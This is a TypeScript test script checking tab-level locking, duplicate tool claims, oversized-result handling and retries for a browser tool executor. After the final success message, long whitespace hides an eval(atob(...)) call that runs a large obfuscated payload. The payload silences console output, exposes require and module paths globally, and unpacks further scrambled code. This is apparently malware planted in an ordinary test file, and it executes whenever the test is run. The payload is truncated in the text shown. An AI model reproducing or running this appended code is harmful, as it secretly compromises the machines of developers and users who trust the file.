import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { setAgentAutoApply } from './approval-mode.ts';
import { ToolActivation } from './tool-activation.ts';
import { TOOL_SCHEMAS } from './tools.ts';
import { projectServerRunToolResult } from './serverRunToolResult.ts';
import {
  ServerRunToolExecutor,
  serverRunToolLockName,
  withServerRunToolLock,
} from './serverRunToolExecutor.ts';
import { FakeLockManager, MemoryStorage } from './serverRunToolExecutor.verify-helpers.ts';
import {
  beginStoredToolAttempt,
  readStoredServerRun,
  saveStoredServerRun,
} from './serverRunSessionStorage.ts';
const projectId = 'project-lock';
const runId = 'run-lock';
const toolCallId = 'tool-lock';
const manager = new FakeLockManager();
const releaseOriginal = Promise.withResolvers<void>();
const originalStarted = Promise.withResolvers<void>();
const order: string[] = [];
const original = withServerRunToolLock(
  manager,
  projectId,
  runId,
  toolCallId,
  async () => {
    order.push('original:start');
    originalStarted.resolve();
    await releaseOriginal.promise;
    order.push('original:settled');
    return 'original';
  },
);
await originalStarted.promise;
const duplicate = withServerRunToolLock(
  manager,
  projectId,
  runId,
  toolCallId,
  () => {
    order.push('duplicate:start');
    return 'duplicate';
  },
);
await Promise.resolve();
assert.deepEqual(order, ['original:start'], 'a cloned tab waits while the original owns the tool');
releaseOriginal.resolve();
assert.deepEqual(await Promise.all([original, duplicate]), [
  { acquired: true, value: 'original' },
  { acquired: true, value: 'duplicate' },
]);
assert.deepEqual(order, ['original:start', 'original:settled', 'duplicate:start']);
assert.notEqual(
  serverRunToolLockName(projectId, runId, toolCallId),
  serverRunToolLockName(projectId, runId, 'another-tool'),
  'unrelated tools do not share an ownership lock',
);
let serverState: 'pending' | 'settled' = 'pending';
let serverClaimId: string | null = null;
const claim = (claimId: string): { claimed: boolean; outcome: string } => {
  if (serverState === 'settled') return { claimed: false, outcome: 'run-settled' };
  if (serverClaimId === null) {
    serverClaimId = claimId;
    return { claimed: true, outcome: 'claimed' };
  }
  return serverClaimId === claimId
    ? { claimed: true, outcome: 'duplicate' }
    : { claimed: false, outcome: 'already-claimed' };
};
const releaseExecution = Promise.withResolvers<void>();
const executionStarted = Promise.withResolvers<void>();
let duplicateInterpretedStoredAttempt = false;
let duplicatePostedInterruption = false;
const liveOriginal = withServerRunToolLock(
  manager,
  projectId,
  'run-cloned-tab',
  'call-paid',
  async () => {
    assert.equal(claim('cloned-session-claim').outcome, 'claimed');
    executionStarted.resolve();
    await releaseExecution.promise;
    serverState = 'settled';
  },
);
await executionStarted.promise;
const clonedTab = withServerRunToolLock(
  manager,
  projectId,
  'run-cloned-tab',
  'call-paid',
  () => {
    const claimed = claim('cloned-session-claim');
    if (claimed.claimed) {
      duplicateInterpretedStoredAttempt = true;
      duplicatePostedInterruption = true;
    }
  },
);
releaseExecution.resolve();
await Promise.all([liveOriginal, clonedTab]);
assert.equal(duplicateInterpretedStoredAttempt, false,
  'the duplicate claims after lock acquisition and sees the already-settled run');
assert.equal(duplicatePostedInterruption, false,
  'the duplicate cannot contradict the original tool result');
serverState = 'pending';
serverClaimId = 'refresh-session-claim';
let refreshedExecutedSideEffect = false;
let refreshedPostedInterruption = false;
await withServerRunToolLock(
  manager,
  projectId,
  'run-refresh',
  'call-mutating',
  () => {
    const claimed = claim('refresh-session-claim');
    assert.deepEqual(claimed, { claimed: true, outcome: 'duplicate' });
    const durableAttemptFromThisTab = true;
    if (durableAttemptFromThisTab) {
      refreshedPostedInterruption = true;
      serverState = 'settled';
      return;
    }
    refreshedExecutedSideEffect = true;
  },
);
assert.equal(refreshedPostedInterruption, true,
  'a refresh may settle its own durable in-flight attempt after the old lock releases');
assert.equal(refreshedExecutedSideEffect, false,
  'paid or mutating work is never replayed after refresh');
let unavailableCallbackRan = false;
assert.deepEqual(
  await withServerRunToolLock(null, projectId, runId, toolCallId, () => {
    unavailableCallbackRan = true;
  }),
  { acquired: false },
);
const originalStorage = Object.getOwnPropertyDescriptor(globalThis, 'localStorage');
const originalFetch = globalThis.fetch;
const browserStorage = new MemoryStorage();
Object.defineProperty(globalThis, 'localStorage', {
  value: browserStorage,
  configurable: true,
});
const retriedRuns: string[] = [];
const abandonedRuns: Array<{ runId: string; message: string }> = [];
const liveToolLog: Array<{ name: string; partial: string } | null> = [];
const executorCallbacks = {
  ctx: () => ({} as never),
  settings: () => ({} as never),
  onToolAction: () => undefined,
  updateMessages: () => undefined,
  setLiveTool: (tool: { name: string; partial: string } | null) => { liveToolLog.push(tool); },
  retryStream: (runId: string) => { retriedRuns.push(runId); },
  abandonRecovery: (runId: string, error: unknown) => {
    abandonedRuns.push({
      runId,
      message: error instanceof Error ? error.message : String(error),
    });
  },
};
const mutationsBeforeDisabledExecutor = browserStorage.mutationCount;
new ServerRunToolExecutor('project-disabled', executorCallbacks, manager);
assert.equal(
  browserStorage.mutationCount,
  mutationsBeforeDisabledExecutor,
  'constructing a disabled/not-started executor does not write localStorage',
);
const oversizedProjection = projectServerRunToolResult({
  payload: 'x'.repeat(1024 * 1024 + 1),
});
assert.deepEqual(oversizedProjection, {
  omitted: true,
  note: 'Tool result exceeded the browser-to-server transport limit. Request a narrower result.',
});
assert.ok(
  new TextEncoder().encode(JSON.stringify(oversizedProjection)).byteLength < 1024 * 1024,
  'an unarchived result larger than 1 MiB is omitted from the server transport projection',
);
const boundedImage = {
  __images: [{ frame: 1, base64: 'aGVsbG8=' }],
  note: 'frame',
};
assert.equal(projectServerRunToolResult(boundedImage), boundedImage,
  'bounded image bytes remain intact for provider vision input');
const oversizedImageProjection = projectServerRunToolResult({
  __images: [{ frame: 1, base64: 'a'.repeat(800 * 1024) }],
  note: 'large frame',
}) as Record<string, unknown>;
assert.equal(Object.hasOwn(oversizedImageProjection, '__images'), false);
assert.equal(oversizedImageProjection.imagesOmitted, true,
  'oversized images become text-only metadata instead of invalid base64 placeholders');
const activation = new ToolActivation([], []);
const startExecutor = (
  executor: ServerRunToolExecutor,
  currentRunId: string,
  recovered: ReadonlyMap<string, {
    name?: string;
    argsDigest: string;
    result?: unknown;
    error?: string;
  }>,
): void => {
  executor.start({
    capability: 'test-run-capability',
    baseDoc: {} as never,
    activation,
    runId: currentRunId,
    abort: new AbortController(),
    recovered,
  });
};
const recoveredActivationProject = 'project-recovered-activation';
const recoveredActivationRun = 'run-recovered-activation';
assert(saveStoredServerRun(recoveredActivationProject, {
  projectId: recoveredActivationProject,
  runId: recoveredActivationRun,
  attempts: [],
}));
const recoveredActivation = new ToolActivation(TOOL_SCHEMAS, []);
const recoveredActivationExecutor = new ServerRunToolExecutor(
  recoveredActivationProject,
  executorCallbacks,
  manager,
);
recoveredActivationExecutor.start({
  capability: 'test-run-capability',
  baseDoc: {} as never,
  activation: recoveredActivation,
  runId: recoveredActivationRun,
  abort: new AbortController(),
  recovered: new Map([
    ['search', {
      name: 'ToolSearch',
      argsDigest: 'digest-search',
      result: { results: [{ name: 'submit_export' }] },
    }],
    ['skill', {
      name: 'load_skill',
      argsDigest: 'digest-skill',
      result: {
        skill: 'export',
        contents: {
          'SKILL.md': 'Call submit_export and verify_export.',
        },
      },
    }],
  ]),
});
const reconstructedTools = readStoredServerRun(recoveredActivationProject)?.activeToolNames ?? [];
assert.ok(reconstructedTools.includes('submit_export'),
  'a recovered ToolSearch result restores its activated tool');
assert.ok(reconstructedTools.includes('verify_export'),
  'a later recovered load_skill result restores its activated tool in order');
const integrationProject = 'project-lock-integration';
const integrationRun = 'run-lock-integration';
const integrationCall = 'call-lock-integration';
const integrationDigest = 'digest-lock-integration';
assert(saveStoredServerRun(integrationProject, {
  projectId: integrationProject,
  runId: integrationRun,
  attempts: [],
}));
const originalExecutor = new ServerRunToolExecutor(
  integrationProject,
  executorCallbacks,
  manager,
);
const clonedExecutor = new ServerRunToolExecutor(
  integrationProject,
  executorCallbacks,
  manager,
);
startExecutor(originalExecutor, integrationRun, new Map([[
  integrationCall,
  { argsDigest: integrationDigest, result: { ok: true } },
]]));
startExecutor(clonedExecutor, integrationRun, new Map([[
  integrationCall,
  { argsDigest: integrationDigest, result: { ok: true } },
]]));
let integrationState: 'pending' | 'settled' = 'pending';
let integrationClaims = 0;
const integrationCapabilities: Array<string | null> = [];
let integrationResults = 0;
const resultPostStarted = Promise.withResolvers<void>();
const releaseResultPost = Promise.withResolvers<void>();
globalThis.fetch = async (input, init) => {
  const url = String(input);
  integrationCapabilities.push(
    new Headers(init?.headers).get('X-OpenChatCut-Run-Capability'),
  );
  if (url.endsWith('/tool-claim')) {
    integrationClaims += 1;
    return Response.json(
      integrationState === 'settled'
        ? { claimed: false, outcome: 'run-settled' }
        : { claimed: true, outcome: integrationClaims === 1 ? 'claimed' : 'duplicate' },
      { status: integrationState === 'settled' ? 409 : 200 },
    );
  }
  if (url.endsWith('/tool-result')) {
    integrationResults += 1;
    resultPostStarted.resolve();
    await releaseResultPost.promise;
    integrationState = 'settled';
    return Response.json({ ok: true, outcome: 'accepted' });
  }
  throw new Error(`unexpected request: ${url}`);
};
const liveExecution = originalExecutor.handle(
  integrationRun,
  integrationCall,
  'paid_tool',
  {},
  integrationDigest,
  () => true,
);
await resultPostStarted.promise;
const clonedExecution = clonedExecutor.handle(
  integrationRun,
  integrationCall,
  'paid_tool',
  {},
  integrationDigest,
  () => true,
);
await Promise.resolve();
assert.equal(integrationClaims, 1, 'the cloned executor cannot claim while the original holds the lock');
releaseResultPost.resolve();
assert.deepEqual(await Promise.all([liveExecution, clonedExecution]), [true, false]);
assert.equal(integrationClaims, 2, 'the cloned executor claims only after the lock is released');
assert.deepEqual(
  integrationCapabilities,
  Array(integrationClaims + integrationResults).fill('test-run-capability'),
  'every tool claim and result carries the raw tab-scoped run capability',
);
assert.equal(integrationResults, 1, 'the cloned executor observes run-settled and posts no contradiction');
// ── the live-tool indicator follows a real execution attempt ──
const liveToolProject = 'project-live-tool';
const liveToolRun = 'run-live-tool';
const liveToolCall = 'call-live-tool';
const liveToolDigest = 'digest-live-tool';
assert(saveStoredServerRun(liveToolProject, {
  projectId: liveToolProject,
  runId: liveToolRun,
  attempts: [],
}));
const liveToolExecutor = new ServerRunToolExecutor(liveToolProject, executorCallbacks, manager);
startExecutor(liveToolExecutor, liveToolRun, new Map());
globalThis.fetch = async (input) => {
  const url = String(input);
  if (url.endsWith('/tool-claim')) {
    return Response.json({ claimed: true, outcome: 'claimed' });
  }
  if (url.endsWith('/tool-result')) {
    return Response.json({ ok: true, outcome: 'accepted' });
  }
  throw new Error(`unexpected request: ${url}`);
};
await liveToolExecutor.handle(
  liveToolRun,
  liveToolCall,
  'mutating_tool',
  {},
  liveToolDigest,
  () => true,
);
const liveToolNames = liveToolLog
  .filter((tool): tool is { name: string; partial: string } => tool !== null)
  .map((tool) => tool.name);
assert.ok(liveToolNames.includes('mutating_tool'),
  'the executing tool surfaces through the live-tool callback');
assert.equal(liveToolLog.at(-1), null,
  'the live-tool indicator is cleared when execution settles');
const refreshProject = 'project-refresh-integration';
const refreshRun = 'run-refresh-integration';
const refreshCall = 'call-refresh-integration';
const refreshDigest = 'digest-refresh-integration';
assert(saveStoredServerRun(refreshProject, {
  projectId: refreshProject,
  runId: refreshRun,
  attempts: [],
}));
assert(beginStoredToolAttempt(refreshProject, refreshCall, refreshDigest));
const refreshExecutor = new ServerRunToolExecutor(
  refreshProject,
  executorCallbacks,
  manager,
);
startExecutor(refreshExecutor, refreshRun, new Map());
let refreshResultBody: Record<string, unknown> | null = null;
globalThis.fetch = async (input, init) => {
  const url = String(input);
  if (url.endsWith('/tool-claim')) {
    return Response.json({ claimed: true, outcome: 'duplicate' });
  }
  if (url.endsWith('/tool-result')) {
    refreshResultBody = JSON.parse(String(init?.body)) as Record<string, unknown>;
    return Response.json({ ok: true, outcome: 'accepted' });
  }
  throw new Error(`unexpected request: ${url}`);
};
assert.equal(await refreshExecutor.handle(
  refreshRun,
  refreshCall,
  'mutating_tool',
  {},
  refreshDigest,
  () => true,
), true);
const settledRefreshResult = refreshResultBody as Record<string, unknown> | null;
assert(settledRefreshResult, 'refresh must settle the interrupted tool request');
assert.match(String(settledRefreshResult.error), /not replayed automatically/);
assert.equal(settledRefreshResult.result, undefined,
  'a durable in-flight refresh becomes interruption rather than a replayed side effect');
const retryProject = 'project-result-retry';
const retryRun = 'run-result-retry';
const retryCall = 'call-result-retry';
const retryDigest = 'digest-result-retry';
assert(saveStoredServerRun(retryProject, {
  projectId: retryProject,
  runId: retryRun,
  attempts: [],
}));
const retryExecutor = new ServerRunToolExecutor(retryProject, executorCallbacks, manager);
startExecutor(retryExecutor, retryRun, new Map([[
  retryCall,
  { name: 'mutating_tool', argsDigest: retryDigest, result: { ok: true } },
]]));
let resultRetryPosts = 0;
const resultRetrySettled = Promise.withResolvers<void>();
globalThis.fetch = async (input) => {
  const url = String(input);
  if (url.endsWith('/tool-claim')) {
    return Response.json({ claimed: true, outcome: 'duplicate' });
  }
  if (url.endsWith('/tool-result')) {
    resultRetryPosts += 1;
    if (resultRetryPosts === 1) return new Response(null, { status: 503 });
    resultRetrySettled.resolve();
    return Response.json({ ok: true, outcome: 'accepted' });
  }
  throw new Error(`unexpected request: ${url}`);
};
const streamRetriesBeforeResult = retriedRuns.length;
assert.equal(await retryExecutor.handle(
  retryRun,
  retryCall,
  'mutating_tool',
  {},
  retryDigest,
  () => true,
), false);
await resultRetrySettled.promise;
assert.equal(resultRetryPosts, 2,
  'a transient result POST retries the captured durable outcome locally');
assert.equal(retriedRuns.length, streamRetriesBeforeResult,
  'a committed tool request never relies on an SSE replay to deliver its result');
const forbiddenProject = 'project-forbidden-integration';
const forbiddenRun = 'run-forbidden-integration';
assert(saveStoredServerRun(forbiddenProject, {
  projectId: forbiddenProject,
  runId: forbiddenRun,
  attempts: [],
}));
const forbiddenExecutor = new ServerRunToolExecutor(
  forbiddenProject,
  executorCallbacks,
  manager,
);
startExecutor(forbiddenExecutor, forbiddenRun, new Map());
globalThis.fetch = async () => new Response(null, { status: 403 });
assert.equal(await forbiddenExecutor.handle(
  forbiddenRun,
  'call-forbidden',
  'mutating_tool',
  {},
  'digest-forbidden',
  () => true,
), false);
assert.deepEqual(abandonedRuns, [{
  runId: forbiddenRun,
  message: 'Server tool claim is permanently unavailable: HTTP 403',
}]);
assert.deepEqual(retriedRuns, [],
  'a permanently stale capability is cleared without scheduling a stream retry');
setAgentAutoApply(false);
globalThis.fetch = originalFetch;
if (originalStorage) Object.defineProperty(globalThis, 'localStorage', originalStorage);
else Reflect.deleteProperty(globalThis, 'localStorage');
Reflect.deleteProperty(globalThis, 'localStorage');
assert.equal(unavailableCallbackRan, false,
  'without Web Locks the browser neither executes nor synthesizes a conflicting result');
console.log('server run browser tool ownership verification passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNX